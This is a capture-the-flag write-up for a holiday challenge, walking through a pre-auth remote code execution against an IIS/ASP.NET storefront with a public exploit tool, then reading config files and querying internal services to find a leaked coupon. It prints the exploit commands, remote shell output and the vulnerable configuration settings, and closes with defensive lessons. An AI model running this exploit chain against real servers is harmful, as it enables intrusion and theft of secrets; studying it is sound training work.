# BONUS OBJECTIVE - NemetwIISt #
| | |
|---|---|
| **Difficulty** | N/A |
| **Category** | Web - RCE |
| **Tools** | Browser, [IISniper](https://github.com/ynsmroztas/iisniper)  |
| **Weakness (CWE)** |  |
[Direct Link](https://nemetwiist-soc.2026.holidayhackchallenge.com/)


## OBJECTIVE : ##
> Jared Folkins on the Castle Approach is eyeing a 50% off coupon at the new NemetwIISt Swirl Candy store, but nobody can beat the SantaSlayte arcade machine. Find a way to claim that 50% off coupon.
 
## HINTS ##
The objective name is the hint: **NemetwIISt** → **NemesIIS**, the ASP.NET / IIS pre-auth RCE (CVE-2026-142748). That's the intended way in.
 
 
---
 
## PROCEDURE ##
 
The storefront dangles a 50% coupon behind an arcade high-score gate, but the game is rigged so you **cannot** win it by playing:
 
1. **SantaSlayte is 100% server-authoritative.** The browser only sends `start` / `flap` / `left` / `right` over a WebSocket; the server owns every game value (score, enemies, physics). You can't tamper the score client-side.
2. **The target is set 1 point above the ceiling.** You need **100,000**; the seeded staff record is **99,999 ("unbeaten")**. Even a flawless run can't reach the target, and `/api/redeem` has an **anti-cheat** that rejects any score you didn't actually earn server-side (a raw `{"score":100000}` POST comes back `flagged: true`).
3. **So the only way through is a server-side flaw** — and the store runs on **Microsoft-IIS/10.0 + ASP.NET** (`X-Powered-By: ASP.NET`). That's NemesIIS territory.

 
The attack path:
 
1. **Pre-auth RCE** on the classic ASP.NET front with NemesIIS (`iisniper.py`).
2. **Map the app** from `web.config`: this box is an **ARR reverse-proxy front** that proxies `/api` + `/ws` to a .NET 8 Kestrel app on `127.0.0.1:5000`, and `/redeem` to a **redeem service on the Docker host** (`:9100`) that "holds the coupon + turnstile secret."
3. **Pivot internally** and read the app's files on disk.
4. The coupon is **leaked in an ops example config** → `BLIZZARDVIP2026FK29Q7`.
5. **Apply the coupon** in the shopping bag → the redeem service records completion at the North Pole. No game, no anti-cheat.
 
---
 
 
## Step 1: Exploit NemesIIS for pre-auth RCE ##
 
NemesIIS (**CVE-2026-142748**, *mitsec / @ynsmroztas*) is a pre-auth RCE against classic ASP.NET Framework sites on IIS. I used the public [iisniper.py](https://github.com/ynsmroztas/iisniper) PoC.
 
```bash
git clone https://github.com/ynsmroztas/IISniper.git
cd IISniper

python3 iisniper.py -u https://nemetwiist-xxxxxxxx.gx.holidayhackchallenge.com/ --body --raw -v
```
 
```
│  VULNERABLE
│  NEMESIIS-RCE:TWIIST-WEB01
│  winsxs: x86_netfx4-aspnet_webadmin_b03f5f7f11d50…
 
iisniper> whoami
│  iis apppool\defaultapppool
```
 
We now have code execution as `iis apppool\defaultapppool` on host **TWIIST-WEB01**!
 

The tool can be a bit unreliable at times and it took me several attempts, re-spawning the environment each time in GateXOR and connecting again using iisniper.
 
---
 
## Step 2: Map the app from web.config ##
 
```bash
  ├─ iisniper> dir /a c:\inetpub\wwwroot
  │  exec  dir /a c:\inetpub\wwwroot
  │  Volume in drive C has no label.
  │   Volume Serial Number is 20DD-CB3D
  │
  │   Directory of c:\inetpub\wwwroot
  │
  │  12/14/2026  06:36 AM    <DIR>          .
  │  11/10/2026  08:31 PM    <DIR>          ..
  │  12/13/2026  06:41 PM            12,361 arcade.html
  │  12/14/2026  05:20 AM    <DIR>          assets
  │  12/14/2026  05:20 AM    <DIR>          css
  │  12/14/2026  06:36 AM            25,115 index.html
  │  12/14/2026  05:20 AM    <DIR>          js
  │  12/13/2026  03:53 PM             1,122 order-archive.aspx
  │  12/14/2026  05:20 AM    <DIR>          vendor
  │  12/31/2026  02:11 PM             2,594 web.config
  │                 4 File(s)         41,192 bytes
  │                 6 Dir(s)  135,279,128,576 bytes free
  |
  ├─ iisniper> type c:\inetpub\wwwroot\web.config
  │  exec  type c:\inetpub\wwwroot\web.config
  │  <?xml version="1.0" encoding="UTF-8"?>
  │  <!--
  │    Classic ASP.NET Framework ROOT site = the NemesIIS (CVE-2026-142748) target.
  │
  │    VULNERABILITY-CRITICAL (do not "fix"):
  │      * NO <httpRuntime targetFramework> attribute -> pre-4.6.2 legacy path handling
  │        stays on. A value of 4.6.2+ closes the bug.
  │      * <compilation defaultLanguage="vb"> -> language-less .aspx compile as VB, which
  │        the injected #ExternalSource source needs. C# breaks it.
  │      * Integrated pipeline (app-pool default). Classic pipeline was not exploitable
  │        in the public labs.
  │
  │    This site also SERVES the storefront static files (copied into the site root) and
  │    REVERSE-PROXIES the dynamic surface (/api, /ws) to the net8.0 app on localhost:5000
  │    via URL Rewrite + ARR. Keeping the proxy limited to /api and /ws means the crafted
  │    exploit request is handled by THIS classic pipeline (where the bug lives), not
  │    forwarded to Kestrel.
  │  -->
  │  <configuration>
  │    <system.web>
  │      <httpRuntime maxRequestLength="8192" requestPathInvalidCharacters="" />
  │      <compilation defaultLanguage="vb" debug="false" />
  │      <customErrors mode="Off" />
  │      <sessionState mode="InProc" />
  │    </system.web>
  │    <system.webServer>
  │      <defaultDocument>
  │        <files>
  │          <clear />
  │          <add value="index.html" />
  │        </files>
  │      </defaultDocument>
  │      <rewrite>
  │        <rules>
  │          <!-- Same-origin /redeem is handled OUTSIDE the container: proxied to the redeem
  │               service running on the Windows HOST (which holds the coupon + turnstile secret).
  │               10.99.99.99:9100 is replaced with the container's default gateway (= the host)
  │               at startup by entrypoint.ps1. The container never sees the secret. -->
  │          <rule name="proxy-redeem" stopProcessing="true">
  │            <match url="^redeem/?$" />
  │            <action type="Rewrite" url="http://172.31.48.1:9100/redeem" />
  │          </rule>
  │          <!-- Proxy only the dynamic surface to the net8.0 app (Kestrel). Everything
  │               else (storefront static + the exploit path) stays on the classic pipeline. -->
  │          <rule name="proxy-dynamic" stopProcessing="true">
  │            <match url="^(api/.*|ws/.*)$" />
  │            <action type="Rewrite" url="http://127.0.0.1:5000/{R:0}" />
  │          </rule>
  │        </rules>
  │      </rewrite>
  │      <!-- PassThrough so the storefront and ASP.NET errors render verbatim (helps the
  │           source-disclosure/error signal the challenge relies on). -->
  │      <httpErrors existingResponse="PassThrough" />
  │    </system.webServer>
  │  </configuration>

```
 
The web root holds the static storefront plus a `web.config` that lays out the whole topology (URL Rewrite + ARR):
 
```xml
<rule name="proxy-redeem" stopProcessing="true">
  <match url="^redeem/?$" />
  <action type="Rewrite" url="http://172.31.48.1:9100/redeem" />
</rule>
```
```xml
<!-- /api + /ws -> .NET 8 Kestrel app on localhost -->
<rule name="proxy-dynamic" stopProcessing="true">
  <match url="^(api/.*|ws/.*)$" />
  <action type="Rewrite" url="http://127.0.0.1:5000/{R:0}" />
</rule>
```
 
Key takeaways:
- This box is just the **ARR front**. The dynamic logic (game, anti-cheat) is the **Kestrel app on `127.0.0.1:5000`**, which **lives on this same disk**.
- `/redeem` is proxied to a **separate service on the host** (`172.31.48.1:9100`) that holds the coupon + turnstile secret — *"the container never sees the secret."*
- Crucially, with RCE on the front I can now talk to **both internal services directly**, and reach parts of them the public proxy doesn't expose. Confirm the internal channel:
 
```bash
  ├─ iisniper> curl -s http://127.0.0.1:5000/api/config
  │  exec  curl -s http://127.0.0.1:5000/api/config
  │  {"product":"TwIISt Reserve Swirl Candy & NOVA-27 Collector Crate","winThreshold":100000,"staffRecord":99999}

```
 
---
 
## Step 3: Find the coupon on disk ##
 
The Kestrel app sits in `C:\app\api`. Locate its JSON:

```bash
├─ iisniper> dir /s /b c:\app\*.json
  │  exec  dir /s /b c:\app\*.json
  │  c:\app\api\appsettings.json
  │  c:\app\api\NemetwIISt.deps.json
  │  c:\app\api\NemetwIISt.runtimeconfig.json
  │  c:\app\api\ops\redeem.config.example.json
  │  c:\app\App_Data\highscores.json
```
 
`appsettings.json` is deliberately bare (the real secret is on the host, as advertised). But the **ops example config** leaks the prize:
 
```bash
  ├─ iisniper> type  c:\app\api\ops\redeem.config.example.json
  │  exec  type  c:\app\api\ops\redeem.config.example.json
  │  {
  │    "coupon": "BLIZZARDVIP2026FK29Q7",
  │    "flag": "REPLACE_WITH_FLAG_FROM_CONTENT_SHEET",
  │    "action": "hard",
  │    "port": 9100,
  │    "environments": {
  │      "dev": {
  │        "apiEndpoint": "https://dev.hhc26-ops.com",
  │        "challengeHash": "REPLACE_WITH_DEV_CHALLENGE_HASH_FROM_CONTENT_SHEET"
  │      },
  │      "prod": {
  │        "apiEndpoint": "https://hhc26-ops.com",
  │        "challengeHash": "REPLACE_WITH_PROD_CHALLENGE_HASH_FROM_CONTENT_SHEET"
  │      }
  │    }
  │  }
```
 
Note the tell: `flag` and `challengeHash` are explicit `REPLACE_WITH_...` placeholders, but **`coupon` is a concrete value** — the real 50%-off code the host redeem service accepts.
 
 
---
 
## Step 4: Claim the coupon ##
 
Add somethign to your shopping cart, go to checkout and apply the coupon you just found.  This completes the challenge

<img width="452" height="628" alt="image" src="https://github.com/user-attachments/assets/82293cd4-60be-4565-92d4-67046ff6fa8d" />


Objective complete. ✅ .... **Or is it??**


If we go to the 'My Orders' page we see an interesting message which implies that there may just be a **100% off** coupon hiding somewhere!

<img width="787" height="895" alt="image" src="https://github.com/user-attachments/assets/a21bddf0-88b3-4b07-ba05-fb5b42326e9f" />

 
---
 
## LESSONS LEARNED : ##
 
- **Patch the framework, not just the app.** NemesIIS only works because of a legacy ASP.NET path-handling quirk left on by omitting `<httpRuntime targetFramework="4.8" />` (anything ≥ 4.6.2 closes it), combined with `defaultLanguage="vb"`, loosened `requestPathInvalidCharacters`, and the integrated pipeline. Keep `targetFramework` current, keep request-path filtering at defaults, and don't run unneeded legacy compile languages.
- **An authoritative server is only as good as its weakest neighbour.** The game and anti-cheat were implemented correctly — truly server-side and un-spoofable — but all that rigour was undone by an RCE on the *front* box sharing the same disk. Security is end-to-end; one foothold collapses the whole trust model.
- **Secrets leak through "example" and ops files.** A real coupon value shipped in `redeem.config.example.json` right next to placeholder flags. Example/sample configs should contain only dummy values, and ops artifacts shouldn't be deployed into a web-reachable app directory at all.
- **Segment internal services and least-privilege the app pool.** The ARR front could freely reach `127.0.0.1:5000` and the host's `:9100`, and the worker could read the Kestrel app's entire directory tree. Network-segment internal services, restrict the app-pool identity's filesystem ACLs, and keep source/config/stores off disks reachable from the internet-facing tier.
- **Verbose errors + source disclosure are an attacker's map.** `customErrors=Off` and `httpErrors existingResponse="PassThrough"` made the box narrate its own internals. Turn verbose errors off in production.
 

 #
[<<< Previous Objective (Ending Epilogue and Thanks)](_ENDING%20EPILOGUE%20%26%20THANKS%20.md)|.........................................................| [Next Objective (BONUS - NemetwIISt: Security Desk) >>>](_BONUS%20OBJECTIVE%20-%20NemetwIISt%20-%20Security%20Desk.md)|
:-|--|-:

